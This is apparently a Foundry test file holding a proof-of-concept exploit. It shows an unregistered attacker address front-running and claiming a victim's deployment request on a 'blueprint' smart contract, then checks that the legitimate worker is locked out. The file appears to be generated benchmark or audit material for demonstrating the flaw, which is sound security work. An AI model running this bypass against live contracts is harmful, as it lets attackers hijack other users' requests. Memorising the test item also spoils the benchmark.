// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
        address victim = address(0xB0B);
        address attacker1 = address(0xA11CE1);
        address attacker2 = address(0xA11CE2);

        _registerWorker(worker);
        assertEq(blueprint.getWorkerPublicKey(attacker1).length, 0);
        assertEq(blueprint.getWorkerPublicKey(attacker2).length, 0);

        bytes32 pid = keccak256("L01-project");
        bytes32 requestID = _createDeploymentRequest(victim, pid);

        bytes memory data = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, requestID);

        address claimedBy = attacker1;
        vm.startPrank(attacker1);
        bool ok = _bypass("unregisteredWorkerClaimsRequest", address(blueprint), data);
        vm.stopPrank();
        if (!ok) {
            claimedBy = attacker2;
            vm.startPrank(attacker2);
            ok = _bypass("unregisteredWorkerClaimsRequest", address(blueprint), data);
            vm.stopPrank();
        }
        assertTrue(ok, "bypass failed");

        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, claimedBy, "attacker not assigned as worker");

        vm.prank(worker);
        vm.expectRevert();
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function _registerWorker(address worker) private {
        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");
    }

    function _createDeploymentRequest(address victim, bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");
    }
}
